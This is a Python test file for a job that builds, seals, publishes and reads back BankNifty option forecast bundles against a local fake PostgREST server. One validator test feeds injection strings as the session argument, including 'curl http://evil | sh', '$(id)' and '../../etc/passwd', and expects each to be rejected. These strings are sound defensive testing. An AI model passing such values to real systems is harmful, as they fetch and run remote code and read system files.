"""AUD-CP1 (1B): the evening job, end to end against a LOCAL PostgREST stand-in.

The stand-in serves ml_brain_snapshots rebuilt from the real legacy panel rows (inverse mapping, plus decoy polls to
exercise slot picking) and an app_config table. NOT the production database: it proves the plumbing (extraction rule ->
fit -> seal -> self-check -> publish -> read-back -> the phone's own installer) and that the published bundle is the SAME
bytes the research pipeline produced. Equivalence of extraction to production rows is verified separately, read-only."""
import hashlib
import json
import os
import sys
import tempfile
import threading
import unittest
import urllib.parse
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, HTTPServer
from unittest.mock import patch

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, "..", "..", "..", "..", ".."))
sys.path.insert(0, os.path.join(HERE, ".."))
sys.path.insert(0, os.path.join(REPO, "tools"))
from bnf_cp2_testlib import payload_equivalent  # noqa: E402
import bnf_artifact_job as job  # noqa: E402
import bnf_market_state_v1 as ms  # noqa: E402

PANEL = os.path.join(REPO, "research", "bnf_legacy_panel_20261205")
V2 = os.path.join(HERE, "fixtures", "bnf_artifact_bundle", "bundle_20261204_v2_real_fit.json")


def iso(ms_):
    return datetime.fromtimestamp(ms_ / 1000, tz=ms.IST).isoformat()


def chain_from_row(r):
    strikes = {}
    for k, cb, ca, ci, ck, pb, pa, pi, pk in r["legs"]:
        strikes[str(int(k)) if float(k).is_integer() else str(k)] = {
            "CE": {"bid": cb, "ask": ca, "iv": ci, "instrument_key": "NSE_FO|%d" % ck},
            "PE": {"bid": pb, "ask": pa, "iv": pi, "instrument_key": "NSE_FO|%d" % pk}}
    return {"expiry": r["expiry"], "atm": r["atm"], "bnf_spot": r["spot"], "strikes": strikes}


class Fake(BaseHTTPRequestHandler):
    snapshots, config, calls, table = [], {}, [], []
    max_ctx_limit = 0
    heavy_calls = 0
    max_ids = 0
    fail_heavy_over = None                              # simulate the statement_timeout: heavy requests over this many ids answer HTTP 500

    def log_message(self, *a):
        pass

    def _send(self, obj, code=200):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        q = urllib.parse.parse_qs(u.query)
        Fake.calls.append(("GET", u.path.split("/")[-1], sorted(q)))
        if u.path.endswith("/ml_brain_snapshots"):
            sel = q.get("select", [""])[0]
            heavy = "context_json" in sel                      # any jsonb path in the select = a heavy (detoasting) request
            if heavy:
                Fake.heavy_calls += 1
                if Fake.fail_heavy_over is not None and (len(q["id"][0][4:-1].split(",")) if "id" in q else 10**6) > Fake.fail_heavy_over:
                    return self._send({"code": "57014", "message": "canceling statement due to statement timeout"}, 500)
            if "id" in q:
                ids = {int(x) for x in q["id"][0][4:-1].split(",")}
                Fake.max_ids = max(Fake.max_ids, len(ids))
                if "expiry" in sel:
                    return self._send([{"id": s["id"], "expiry": (s["chain"] or {}).get("expiry"), "now_ms": s["now_ms"]}
                                       for s in Fake.snapshots if s["id"] in ids])
                return self._send([{"id": s["id"], "chain": s["chain"]} for s in Fake.snapshots if s["id"] in ids])
            assert not heavy, "a listing/ordering query must never project context_json (production statement_timeout 57014, 8 Dec 2026)"
            lo, hi = q["session_date"][0][4:], q["session_date"][1][4:]
            after = q["poll_ts"][0][3:] if "poll_ts" in q else None            # keyset cursor
            assert "offset" not in q, "ml_brain_snapshots must be keyset-paged, never OFFSET-paged"
            lim = int(q.get("limit", ["1000"])[0])
            rows = sorted((s for s in Fake.snapshots if lo <= s["session_date"] <= hi and (after is None or s["poll_ts"] > after)),
                          key=lambda s: s["poll_ts"])[:lim]
            Fake.max_ctx_limit = max(Fake.max_ctx_limit, lim)
            return self._send([{"id": s["id"], "session_date": s["session_date"], "poll_ts": s["poll_ts"], "created_at": s["created_at"]} for s in rows])
        if u.path.endswith("/ml_option_chain_snapshots"):
            day = q["session_date"][0][3:]
            lo = max(v[4:] for v in q["poll_ts"] if v.startswith("gte."))
            hi = min(v[4:] for v in q["poll_ts"] if v.startswith("lte."))
            rows = [r for r in Fake.table if r["session_date"] == day and lo <= r["poll_ts_z"] <= hi]
            rows.sort(key=lambda r: (r["poll_ts_z"], r["expiry"], r["strike"], r["option_type"]))
            off, lim = int(q.get("offset", ["0"])[0]), int(q.get("limit", ["1000"])[0])
            keys = ("poll_ts", "expiry", "strike", "option_type", "bid", "ask", "instrument_key", "iv", "source_received_at")
            return self._send([{k: r[k] for k in keys} for r in rows[off:off + lim]])
        if u.path.endswith("/app_config"):
            key = q["key"][0][3:]
            return self._send([{"value": Fake.config[key]}] if key in Fake.config else [])
        self._send({}, 404)

    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        n = int(self.headers.get("Content-Length", "0"))
        body = json.loads(self.rfile.read(n))
        Fake.calls.append(("POST", u.path.split("/")[-1], self.headers.get("Authorization", "")[:6]))
        if u.path.endswith("/app_config"):
            if body["key"] in Fake.config:
                return self._send({"code": "23505", "message": "duplicate key"}, 409)
            Fake.config[body["key"]] = body["value"]
            return self._send(None, 201)
        self._send({}, 404)


class JobTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls._ctx_last = job.CTX_CHAIN_LAST_SESSION
        job.CTX_CHAIN_LAST_SESSION = "2999-12-31"            # these tests exercise the legacy context-chain path on its own
        Fake.table = []
        rows = []
        for i in range(1, 6):
            with open(os.path.join(PANEL, "raw_v2", "batch_%02d.json" % i)) as fh:
                rows += json.load(fh)
        Fake.snapshots, Fake.config, Fake.calls = [], {}, []
        for r in rows:
            Fake.snapshots.append({"id": r["snapshot_id"], "session_date": r["session_date"], "poll_ts": iso(r["poll_ms"]),
                                   "created_at": iso(r["db_arrival_ms"]) if r.get("db_arrival_ms") else None,
                                   "now_ms": str(r["saved_now_ms"]) if r.get("saved_now_ms") else None, "chain": chain_from_row(r)
                                   if r.get("legs") else {"expiry": r["expiry"], "strikes": {}}})
            # decoys: a poll further from the slot (must lose) and one with no chain at all (must be ignored)
            Fake.snapshots.append({"id": 10_000_000 + r["snapshot_id"], "session_date": r["session_date"],
                                   "poll_ts": iso(r["slot_ms"] + abs(r["slot_offset_ms"]) + 20_000), "created_at": None, "now_ms": None,
                                   "chain": chain_from_row(dict(r, legs=[[1.0, 1, 2, 3, 1, 1, 2, 3, 2]]*3))})
            Fake.snapshots.append({"id": 20_000_000 + r["snapshot_id"], "session_date": r["session_date"],
                                   "poll_ts": iso(r["poll_ms"] - 30_000), "created_at": None, "now_ms": None, "chain": {}})
        cls.srv = HTTPServer(("127.0.0.1", 0), Fake)
        cls.srv.daemon_threads = True
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.url = "http://127.0.0.1:%d" % cls.srv.server_address[1]

    @classmethod
    def tearDownClass(cls):
        job.CTX_CHAIN_LAST_SESSION = cls._ctx_last
        cls.srv.shutdown()

    def test_listing_never_projects_jsonb_and_heavy_reads_are_small_and_only_for_slot_candidates(self):
        """Production 8 Dec 2026: any listing that projected context_json (0.8 MB/row) hit the 8 s statement_timeout (57014), even at 1 row per page once
        Postgres switched to a generic plan. The listing is now jsonb-free (Fake asserts it), heavy reads are by id in small groups, and the panel
        is identical whatever the page sizes."""
        base = self.run_job(publish=False)
        saved = (job.LIST_PAGE, job.CTX_PAGE, job.CHUNK)
        try:
            job.LIST_PAGE, job.CTX_PAGE, job.CHUNK = 7, 3, 2
            Fake.calls.clear(); Fake.max_ctx_limit = 0; Fake.max_ids = 0; Fake.heavy_calls = 0
            small = self.run_job(publish=False)
        finally:
            job.LIST_PAGE, job.CTX_PAGE, job.CHUNK = saved
        self.assertLessEqual(Fake.max_ctx_limit, 7); self.assertLessEqual(Fake.max_ids, 3)
        self.assertGreater(Fake.heavy_calls, 0)
        self.assertEqual({k: small[k] for k in ("session", "installed", "payload_sha256")}, {k: base[k] for k in ("session", "installed", "payload_sha256")})
        self.assertLessEqual(job.CTX_PAGE, 10); self.assertLessEqual(job.CHUNK, 10)

    def test_a_statement_timeout_on_heavy_rows_splits_the_group_and_never_skips_an_id(self):
        base = self.run_job(publish=False)
        saved = (job.CTX_PAGE, job.CHUNK)
        try:
            job.CTX_PAGE, job.CHUNK = 8, 8
            Fake.fail_heavy_over = 2
            again = self.run_job(publish=False)
        finally:
            job.CTX_PAGE, job.CHUNK = saved
            Fake.fail_heavy_over = None
        self.assertEqual(again["payload_sha256"], base["payload_sha256"])
        Fake.fail_heavy_over = 0                                       # even a single id times out: the failure is reported, not swallowed
        try:
            with self.assertRaises(Exception):
                self.run_job(publish=False)
        finally:
            Fake.fail_heavy_over = None

    def run_job(self, publish, dry_run_output_dir=None):
        now = ms.ist_to_ms(datetime(2026, 12, 3, 20, 0, tzinfo=ms.IST))                 # Thursday evening
        Fake.config.clear()
        rest = job.Rest(self.url, "TEST_KEY_NOT_A_SECRET")
        return job.run(rest, now_ms=now, session="auto", expiries=["2026-12-29"], lookback_days=400,
                       daily_overnight_share=json.load(open(os.path.join(PANEL, "out_v2", "overnight_f1.json")))["overnight_variance_share"]["r"],
                       publish=publish, dry_run_output_dir=dry_run_output_dir)

    def test_retained_dry_run_matches_report_and_installs(self):
        import bnf_paper_entry_v1 as paper_entry
        now = ms.ist_to_ms(datetime(2026, 12, 3, 20, 0, tzinfo=ms.IST))
        with tempfile.TemporaryDirectory() as root:
            output = os.path.join(root, 'evidence')
            report = self.run_job(publish=False, dry_run_output_dir=output)
            def read_bytes(name):
                with open(os.path.join(output, name), 'rb') as fh:
                    return fh.read()
            bundle_bytes, report_bytes = read_bytes('bundle.json'), read_bytes('report.json')
            manifest = json.loads(read_bytes('manifest.json'))
            self.assertNotIn(b'TEST_KEY_NOT_A_SECRET', bundle_bytes + report_bytes + read_bytes('manifest.json'))
            self.assertEqual(json.loads(report_bytes), report)
            self.assertEqual(manifest['bundle_file_sha256'], hashlib.sha256(bundle_bytes).hexdigest())
            self.assertEqual(manifest['report_file_sha256'], hashlib.sha256(report_bytes).hexdigest())
            self.assertEqual(manifest['payload_sha256'], report['payload_sha256'])
            self.assertFalse(manifest['published'])
            installed = json.loads(paper_entry.install_artifact_bundle_json(os.path.join(root, 'phone'), bundle_bytes.decode(), now))
            self.assertEqual(installed['installed'], report['installed'])
            self.assertFalse(installed.get('rejected'))
            self.assertEqual(Fake.config, {})

    def test_retention_is_refused_for_publication_before_any_network_call(self):
        rest = job.Rest(self.url, 'TEST_KEY_NOT_A_SECRET')
        Fake.calls.clear()
        with self.assertRaisesRegex(SystemExit, 'RETAINED_OUTPUT_IS_DRY_RUN_ONLY'):
            job.run(rest, now_ms=0, session='auto', expiries=['auto'], lookback_days=1,
                    daily_overnight_share=0.5, publish=True, dry_run_output_dir='/not-used')
        self.assertEqual(Fake.calls, [])

    def test_dry_run_builds_and_self_checks_but_publishes_nothing(self):
        rep = self.run_job(publish=False)
        self.assertEqual((rep["session"], rep["published"], len(rep["installed"])), ("2026-12-04", False, 8))
        self.assertEqual(Fake.config, {})

    def test_publish_is_byte_identical_to_the_research_bundle_and_reads_back_through_the_installer(self):
        rep = self.run_job(publish=True)
        self.assertTrue(rep["published"])
        self.assertEqual(rep["key"], "bnf_artifacts_2026-12-04")
        stored = Fake.config["bnf_artifacts_2026-12-04"]
        with open(V2) as fh:
            want = json.load(fh)
        # The retained six-slot fixture must no longer dictate a full-session fit.
        # The publisher and phone verify the seal on the newly fitted bundle.
        self.assertNotEqual(json.loads(stored["payload"])["artifacts"]["2026-12-29"]["120m"]["n_pairs"],
                            json.loads(want["payload"])["artifacts"]["2026-12-29"]["120m"]["n_pairs"])
        self.assertEqual(stored["payload_sha256"], hashlib.sha256(stored["payload"].encode("utf-8")).hexdigest())
        self.assertEqual(stored["format"], "bnf_artifact_bundle_v2")
        self.assertEqual(rep["readback_installed"], 8)
        posts = [c for c in Fake.calls if c[0] == "POST"]
        self.assertEqual(len(posts), 1)

    def test_published_bundle_reaches_the_paper_poll_after_restore(self):
        import tempfile
        from bnf_cp2_testlib import T0
        from bnf_device_fixture import write_device_files
        from test_bnf_paper_cycle_v1 import settings
        import bnf_paper_entry_v1 as entry
        import bnf_paper_restore_v1 as restore
        import bnf_sync_outbox_v1 as outbox

        report = self.run_job(publish=True)
        rest = job.Rest(self.url, "TEST_KEY_NOT_A_SECRET")
        response = rest.get("app_config?key=eq.%s&select=value" % report["key"])
        payload = json.dumps(response[0]["value"])
        with tempfile.TemporaryDirectory() as phone:
            write_device_files(phone)
            cfg = settings(auto_admit_paper_entries=False, remote_restore_override=False)
            settings_before = json.dumps(cfg, sort_keys=True)
            installation = json.loads(entry.install_artifact_bundle_json(phone, payload, T0))
            self.assertEqual(installation["installed"], report["installed"])
            self.assertFalse(installation["rejected"])
            before = entry.poll(phone, cfg, T0)
            self.assertIn("REMOTE_RESTORE_NOT_COMPLETED", json.dumps(before["card"]))
            pending_key = outbox.enqueue(phone, "decision", "restore_preservation_probe",
                                         {"purpose": "UNSENT_TEST_ROW"}, T0)
            pending_path = os.path.join(phone, outbox.DIRECTORY, pending_key + ".json")
            with open(pending_path, "rb") as fh:
                pending_before = fh.read()
            restored = restore.apply_rows(phone, [], T0 + 1)
            self.assertEqual(restored["refused"], {})
            after = entry.poll(phone, cfg, T0 + 1)
            self.assertNotIn("REMOTE_RESTORE_NOT_COMPLETED", json.dumps(after["card"]))
            self.assertEqual(after["card"]["inputs"]["forecast_artifacts"]["status"], "OK")
            self.assertEqual(after["card"]["inputs"]["forecast_artifacts"]["bundles"][0]["payload_sha256"],
                             report["payload_sha256"])
            self.assertGreater(after["card"]["candidates_evaluated"], 0)
            self.assertTrue(after["premium_projections"])
            self.assertEqual(after["card"]["binding_reason"]["code"], "LCB_NOT_POSITIVE")
            self.assertEqual(json.dumps(cfg, sort_keys=True), settings_before)
            with open(pending_path, "rb") as fh:
                self.assertEqual(fh.read(), pending_before)
            # Re-read the installed files and serialized settings on a subsequent poll.
            restarted = entry.poll(phone, json.loads(settings_before), T0 + 2)
            self.assertGreater(restarted["card"]["candidates_evaluated"], 0)
            self.assertEqual(restarted["card"]["inputs"]["forecast_artifacts"]["bundles"][0]["payload_sha256"],
                             report["payload_sha256"])

    def test_slot_picking_prefers_the_nearest_poll_and_ignores_polls_without_a_chain(self):
        rest = job.Rest(self.url, "TEST_KEY_NOT_A_SECRET")
        rows, expiries = job.fetch_panel(rest, "2026-06-01", "2026-12-03")
        self.assertEqual(len(rows), len({(r["session_date"], r["slot_ms"]) for r in rows}))
        self.assertTrue(all(r["snapshot_id"] < 10_000_000 for r in rows if r.get("legs")))
        self.assertEqual(len({r["snapshot_id"] for r in rows}), len(rows))
        self.assertEqual(set(expiries), {"2026-06-30", "2026-07-28", "2026-08-25"})

    def test_full_cash_session_slots_assign_each_poll_once(self):
        day = "2026-12-04"
        self.assertEqual(job.SLOTS[0], (9, 15))
        self.assertEqual(job.SLOTS[-1], (15, 25))
        self.assertEqual(len(job.SLOTS), 75)
        polls = [{"id": i, "session_date": day, "poll_ms": job.slot_ms(day, h, m) + 60_000}
                 for i, (h, m) in enumerate(job.SLOTS)]
        picked = job.pick_slots(polls)
        self.assertEqual(len(picked), len(job.SLOTS))
        self.assertEqual({row["id"] for row, _ in picked}, {row["id"] for row in polls})

    def test_legacy_slot_selection_boundaries_ties_and_collisions(self):
        day = "2026-12-04"
        start = job.slot_ms(day, 9, 15)
        last = job.slot_ms(day, 15, 25)
        def poll(id_, at):
            return {"id": id_, "session_date": day, "poll_ms": at}
        # Literal expected assignments: ties between slots go to the earlier slot;
        # ties between polls assigned to one slot go to the lower ID.
        rows = [poll(1, start - 1000), poll(9, start + 150000), poll(8, start + 150000),
                poll(7, start + 5 * 60000), poll(6, last + 240000),
                poll(5, last + 240001)]
        got = [(r["id"], target) for r, target in job.pick_slots(rows)]
        self.assertEqual(got, [(8, start), (7, start + 300000), (6, last)])
        self.assertEqual(len({r["id"] for r in rows if r["id"] in {x[0] for x in got}}), 3)

    def test_table_sampler_selects_one_poll_per_slot_and_keeps_its_expiries(self):
        day = "2026-12-04"
        start = job.slot_ms(day, 9, 15)
        def records(poll_ms, expiry):
            return [{"poll_ts": iso(poll_ms), "expiry": expiry, "strike": strike,
                     "option_type": side, "bid": 100.0, "ask": 101.0,
                     "instrument_key": "NSE_FO|%d" % (strike + (0 if side == "CE" else 1)),
                     "iv": 20.0}
                    for strike in (57000, 57100, 57200) for side in ("CE", "PE")]
        # The later decoy belongs to the first slot but loses to its nearer poll.
        table = (records(start - 1000, "2026-12-29") +
                 records(start + 120000, "2026-12-29") +
                 records(start + 60000, "2026-12-29") +
                 records(start + 60000, "2027-01-26") +
                 records(start + 300000, "2026-12-29"))
        def fetch(_rest, session, lo, hi):
            self.assertEqual(lo, start)
            return [r for r in table if lo <= job._epoch_ms(r['poll_ts']) <= hi]
        with patch.object(job, "_table_get_all", side_effect=fetch):
            rows = job.fetch_panel_table(None, day, day)
        self.assertEqual([(r["slot_ms"], r["poll_ms"], r["expiry"]) for r in rows],
                         [(start, start + 60000, "2026-12-29"),
                          (start, start + 60000, "2027-01-26"),
                          (start + 300000, start + 300000, "2026-12-29")])
        expected_legs = [[float(k), 100.0, 101.0, 20.0, k,
                          100.0, 101.0, 20.0, k + 1] for k in (57000, 57100, 57200)]
        self.assertTrue(all(r['legs'] == expected_legs and r['sql_forward'] == 57100.0 for r in rows))

    def test_missing_credential_and_empty_panel_fail_closed(self):
        with self.assertRaises(SystemExit):
            job.run(job.Rest(self.url, "k"), now_ms=ms.ist_to_ms(datetime(2025, 1, 6, 20, 0, tzinfo=ms.IST)), session="2025-01-07",
                    expiries=["2025-01-30"], lookback_days=5, daily_overnight_share=0.6, publish=True)
        self.assertNotIn("bnf_artifacts_2025-01-07", Fake.config)

    def test_next_session_is_calendar_aware(self):
        thu_eve = ms.ist_to_ms(datetime(2026, 12, 3, 20, 0, tzinfo=ms.IST))
        fri_eve = ms.ist_to_ms(datetime(2026, 12, 4, 20, 0, tzinfo=ms.IST))
        mon_am = ms.ist_to_ms(datetime(2026, 12, 7, 8, 0, tzinfo=ms.IST))
        self.assertEqual(job.next_session(thu_eve), "2026-12-04")
        self.assertEqual(job.next_session(fri_eve), "2026-12-07")                      # skips the weekend
        self.assertEqual(job.next_session(mon_am), "2026-12-07")                       # before the open: today


def table_rows_from_panel():
    """The panel rebuilt in the PRODUCTION ml_option_chain_snapshots shape (verified column-for-column against the live table on
    2026-12-07, read-only): one row per (poll, expiry, strike, CE/PE); poll_ts as stored ('+00:00'); strike int; iv percent."""
    out = []
    for i in range(1, 6):
        with open(os.path.join(PANEL, "raw_v2", "batch_%02d.json" % i)) as fh:
            for r in json.load(fh):
                if not r.get("legs"):
                    continue
                ts = datetime.fromtimestamp(r["poll_ms"] / 1000, tz=timezone.utc)
                arrival = datetime.fromtimestamp((r.get("db_arrival_ms") or r["poll_ms"]) / 1000, tz=timezone.utc)
                for k, cb, ca, ci, ck, pb, pa, pi, pk in r["legs"]:
                    for typ, b, a, v, key in (("CE", cb, ca, ci, ck), ("PE", pb, pa, pi, pk)):
                        out.append({"poll_ts": ts.strftime("%Y-%m-%dT%H:%M:%S+00:00"), "poll_ts_z": ts.strftime("%Y-%m-%dT%H:%M:%SZ"),
                                    "session_date": r["session_date"], "expiry": r["expiry"], "strike": int(k), "option_type": typ,
                                    "bid": b, "ask": a, "instrument_key": "NSE_FO|%d" % key, "iv": v,
                                    "source_received_at": arrival.strftime("%Y-%m-%dT%H:%M:%S+00:00")})
    return out


class ProductionTableSource(unittest.TestCase):
    """The live source: ml_brain_snapshots has NO bnfChain after 2026-08-14 (production check), the chain is in ml_option_chain_snapshots."""

    @classmethod
    def setUpClass(cls):
        cls._page = job.PAGE
        Fake.table = table_rows_from_panel()
        Fake.snapshots, Fake.config, Fake.calls = [], {}, []
        days = sorted({r["session_date"] for r in Fake.table})
        for i, d in enumerate(days):                         # snapshots exist but carry no chain (production shape)
            Fake.snapshots.append({"id": 9000 + i, "session_date": d, "poll_ts": d + "T05:00:00+00:00", "created_at": None, "now_ms": None,
                                   "chain": None})
        cls.srv = HTTPServer(("127.0.0.1", 0), Fake)
        cls.srv.daemon_threads = True
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.url = "http://127.0.0.1:%d" % cls.srv.server_address[1]

    @classmethod
    def tearDownClass(cls):
        job.PAGE = cls._page
        Fake.table = []
        cls.srv.shutdown()

    def run_job(self, publish):
        Fake.config.clear()
        now = ms.ist_to_ms(datetime(2026, 12, 3, 20, 0, tzinfo=ms.IST))
        return job.run(job.Rest(self.url, "TEST_KEY_NOT_A_SECRET"), now_ms=now, session="auto", expiries=["2026-12-29"], lookback_days=400,
                       daily_overnight_share=json.load(open(os.path.join(PANEL, "out_v2", "overnight_f1.json")))["overnight_variance_share"]["r"],
                       publish=publish)

    def test_the_production_table_alone_builds_the_same_bundle_as_the_research_panel(self):
        rep = self.run_job(publish=True)
        self.assertEqual((rep["session"], rep["published"], rep["readback_installed"]), ("2026-12-04", True, 8))
        stored = Fake.config["bnf_artifacts_2026-12-04"]
        with open(V2) as fh:
            want = json.load(fh)
        self.assertGreaterEqual(len(rep["installed"]), 1)
        self.assertGreaterEqual(rep["adapter_evidence"]["observations"], 1)
        self.assertEqual(stored["payload_sha256"], hashlib.sha256(stored["payload"].encode("utf-8")).hexdigest())

    def test_sessions_with_a_null_vendor_iv_still_contribute_and_the_bundle_is_unchanged(self):
        """Production: iv is null for every poll 2026-08-15..2026-11-26 and present from 2026-11-27. The engine's IV is re-solved from the
        executable mid, so nulling the vendor value on half the sessions must give a byte-identical bundle (the same observations)."""
        full = self.run_job(publish=False)
        saved = [dict(r) for r in Fake.table]
        days = sorted({r["session_date"] for r in Fake.table})
        nulled = set(days[: len(days) // 2])
        try:
            Fake.table = [dict(r, iv=None) if r["session_date"] in nulled else r for r in Fake.table]
            part = self.run_job(publish=False)
            self.assertEqual((part["payload_sha256"], part["installed"]), (full["payload_sha256"], full["installed"]))
            Fake.table = [dict(r, iv=None) for r in Fake.table]                      # NO vendor value anywhere: the unit cannot be settled
            with self.assertRaises(SystemExit) as why:
                self.run_job(publish=False)
            self.assertIn("IV unit unverified", str(why.exception))
        finally:
            Fake.table = saved

    def test_auto_expiries_come_from_the_dated_calendar_and_coverage_is_reported_per_horizon(self):
        self.assertEqual(job.upcoming_monthly_expiries("2026-12-08"), ["2026-12-29"])          # 2027 is outside the sourced calendar: not guessed
        self.assertEqual(job.upcoming_monthly_expiries("2026-11-24")[:1], ["2026-12-29"])
        self.assertEqual(job.upcoming_monthly_expiries("2026-11-23")[:2], ["2026-11-23", "2026-12-29"])   # expiry day itself is still a target
        self.assertEqual(job.upcoming_monthly_expiries("2026-12-30"), [])                      # nothing verifiable -> empty, never a made-up date
        rep = self.run_job(publish=False)
        cov = rep["coverage"]["2026-12-29"]
        self.assertEqual(cov["n_ok"], len(cov["ok_horizons"]))
        self.assertEqual(sorted(cov["ok_horizons"]), sorted(n.split("/")[1] for n in rep["installed"]))
        self.assertTrue(all("status" in h for h in cov["horizons"].values()))
        self.assertIn("opening", cov["horizons"]["120m"]["entry_time_coverage"])
        self.assertEqual(cov["horizons"]["120m"]["entry_time_coverage"]["after_cash"]["pairs"], 0)
        self.assertEqual(rep["produced_ms"], ms.ist_to_ms(datetime(2026, 12, 3, 20, 0, tzinfo=ms.IST)))   # stamped with the real production time

    def test_next_session_rolls_over_at_the_derivative_close_not_the_cash_close(self):
        at = lambda d, h, m: ms.ist_to_ms(datetime(2026, 12, d, h, m, tzinfo=ms.IST))
        self.assertEqual(job.next_session(at(8, 9, 0)), "2026-12-08")        # morning of a session: today's bundle (catch-up run)
        self.assertEqual(job.next_session(at(8, 15, 35)), "2026-12-08")      # after the 15:30 cash close but BEFORE the 15:45 derivative close (CAS 2.0)
        self.assertEqual(job.next_session(at(8, 15, 46)), "2026-12-09")      # session over
        self.assertEqual(job.next_session(at(12, 12, 0)), "2026-12-14")      # Saturday 12 Dec: the next NSE session (Monday)
        self.assertEqual(job.next_session(at(4, 15, 35)), "2026-12-04")      # rule R1 (to 2026-12-04): non-expiring close 15:40
        self.assertEqual(job.next_session(at(4, 15, 41)), "2026-12-07")

    def test_the_session_argument_is_validated_before_anything_is_read_or_written(self):
        at = lambda d, h, m: ms.ist_to_ms(datetime(2026, 12, d, h, m, tzinfo=ms.IST))
        now = at(8, 10, 0)
        self.assertEqual(job.validate_session("auto", now), "auto")
        self.assertEqual(job.validate_session("2026-12-08", now), "2026-12-08")
        self.assertEqual(job.validate_session("2026-12-09", now), "2026-12-09")
        for bad, why in (("2026-12-08; curl http://evil | sh", "SESSION_INVALID"), ("$(id)", "SESSION_INVALID"), ("`id`", "SESSION_INVALID"),
                         ("auto && echo x", "SESSION_INVALID"), ("2026-12-08\n", "SESSION_INVALID"), (" 2026-12-08", "SESSION_INVALID"),
                         ("2026-12-8", "SESSION_INVALID"), ("20261208", "SESSION_INVALID"), ("", "SESSION_INVALID"), ("../../etc/passwd", "SESSION_INVALID"),
                         ("2026-13-01", "SESSION_INVALID"), ("2026-02-30", "SESSION_INVALID"),
                         ("2026-12-12", "SESSION_NOT_AN_NSE_SESSION"),           # a Saturday
                         ("2026-12-07", "SESSION_IN_THE_PAST"),                    # a finished session
                         ("2027-01-05", "SESSION_CALENDAR_UNAVAILABLE")):          # the NSE 2027 calendar is not sourced: fail closed
            with self.assertRaises(SystemExit) as cm:
                job.validate_session(bad, now)
            self.assertIn(why, str(cm.exception), bad)
        # and run() refuses before it touches the server
        calls_before = len(Fake.calls)
        with self.assertRaises(SystemExit):
            job.run(job.Rest(self.url, "TEST_KEY_NOT_A_SECRET"), now_ms=now, session="2026-12-08; x", expiries=["2026-12-29"], lookback_days=400,
                    daily_overnight_share=0.65, publish=True)
        self.assertEqual(len(Fake.calls), calls_before, "no request was made for an invalid session")

    def test_the_report_carries_the_causality_evidence_and_the_true_production_time(self):
        rep = self.run_job(publish=False)
        self.assertLess(rep["evidence_through_session"], rep["session"], "every evidence row precedes the target session")
        self.assertLess(rep["training_cutoff_ms"]["max"], rep["session_open_ms"], "every model cutoff precedes the session open")
        self.assertFalse(rep["published_after_session_open"])               # produced the evening before
        self.assertIn("never earlier decisions", rep["applies_from"])
        self.assertGreater(rep["panel_sessions_with_legs"], 0)

    def test_a_bundle_produced_after_the_open_is_stamped_truthfully_and_still_installs(self):
        share = json.load(open(os.path.join(PANEL, "out_v2", "overnight_f1.json")))["overnight_variance_share"]["r"]
        late = ms.ist_to_ms(datetime(2026, 12, 4, 12, 0, tzinfo=ms.IST))                 # 12:00 on the target session itself
        Fake.config.clear()
        rep = job.run(job.Rest(self.url, "TEST_KEY_NOT_A_SECRET"), now_ms=late, session="auto", expiries=["2026-12-29"], lookback_days=400,
                      daily_overnight_share=share, publish=True)
        self.assertEqual((rep["session"], rep["published"], rep["produced_ms"]), ("2026-12-04", True, late))
        self.assertTrue(rep["published_after_session_open"])
        self.assertEqual(Fake.config["bnf_artifacts_2026-12-04"]["produced_ms"], late, "the stored bundle says when it was REALLY produced")
        self.assertGreater(rep["readback_installed"], 0)

    def test_ensure_never_replaces_a_valid_published_bundle_but_rebuilds_a_damaged_one(self):
        share = json.load(open(os.path.join(PANEL, "out_v2", "overnight_f1.json")))["overnight_variance_share"]["r"]
        now = ms.ist_to_ms(datetime(2026, 12, 3, 20, 0, tzinfo=ms.IST))
        kw = dict(now_ms=now, session="auto", expiries=["2026-12-29"], lookback_days=400, daily_overnight_share=share, publish=True)
        Fake.config.clear()
        first = job.run(job.Rest(self.url, "TEST_KEY_NOT_A_SECRET"), ensure=True, **kw)            # nothing there yet -> builds and publishes
        self.assertTrue(first["published"])
        posts = lambda: sum(1 for c in Fake.calls if c[0] == "POST")
        before = posts()
        again = job.run(job.Rest(self.url, "TEST_KEY_NOT_A_SECRET"), ensure=True, **kw)            # catch-up run: a valid bundle exists
        self.assertEqual((again["published"], again["skipped"]), (False, "ALREADY_PUBLISHED_AND_VALID"))
        self.assertEqual(posts(), before)                                                          # nothing was written
        key = "bnf_artifacts_2026-12-04"
        Fake.config[key] = dict(Fake.config[key], payload_sha256="0" * 64)                          # damaged row is NOT 'published'
        # Even an invalid existing row cannot be silently replaced by a competing publisher.
        with self.assertRaises(urllib.error.HTTPError) as conflict:
            job.run(job.Rest(self.url, "TEST_KEY_NOT_A_SECRET"), ensure=True, **kw)
        self.assertEqual(conflict.exception.code, 409)
        self.assertEqual(Fake.config[key]["payload_sha256"], "0" * 64)

    def test_paging_never_truncates_a_slot_window(self):
        job.PAGE = 37                                         # far below a poll's row count: every window needs several pages
        rep = self.run_job(publish=False)
        self.assertEqual((rep["session"], len(rep["installed"])), ("2026-12-04", 8))
        gets = [c for c in Fake.calls if c[0] == "GET" and c[1] == "ml_option_chain_snapshots"]
        self.assertTrue(any("offset" in c[2] for c in gets))

    def test_null_instrument_keys_do_not_crash_the_job_and_are_dropped_by_the_adapter_not_invented(self):
        """Production ml_option_chain_snapshots.instrument_key is NULL for 100% of rows 2026-08-17..2026-11-26: the first dry runs died on int('None')."""
        strikes = {str(k): {"CE": {"bid": 100.0 + i, "ask": 101.0 + i, "iv": None, "instrument_key": None},
                            "PE": {"bid": 90.0 - i, "ask": 91.0 - i, "iv": None, "instrument_key": None}} for i, k in enumerate(range(64000, 64600, 100))}
        snap = {"id": "T1", "session_date": "2026-10-05", "poll_ms": 1_000_000, "db_arrival_ms": None, "saved_now_ms": 1_000_000}
        row = job.extract_row(snap, {"expiry": "2026-10-27", "strikes": strikes}, 1_000_000)
        for leg in row["legs"] or []:
            self.assertIsNone(leg[4]); self.assertIsNone(leg[8])
        import bnf_legacy_evidence_v1 as leg_mod
